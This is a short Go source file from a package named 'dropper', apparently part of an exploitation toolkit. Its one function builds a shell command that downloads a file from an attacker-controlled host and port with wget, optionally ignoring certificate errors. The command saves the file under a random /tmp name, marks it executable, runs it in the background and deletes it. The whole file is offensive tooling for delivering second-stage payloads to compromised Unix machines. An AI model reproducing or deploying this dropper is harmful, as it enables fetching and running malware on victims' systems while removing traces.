package dropper
import "fmt"
func (unix *UnixPayload) WgetHTTPEx(lhost string, lport int, ssl bool, downloadFile string) string {
	output := "/tmp/" + random.RandLetters(3)

	if ssl {
		return fmt.Sprintf("wget --no-check-certificate -O %s https://%s:%d/%s && chmod +x %s && %s & rm -f %s",
			output, lhost, lport, downloadFile, output, output, output)
	}

	return fmt.Sprintf("wget -O %s http://%s:%d/%s && chmod +x %s && %s & rm -f %s",
		output, lhost, lport, downloadFile, output, output, output)
}

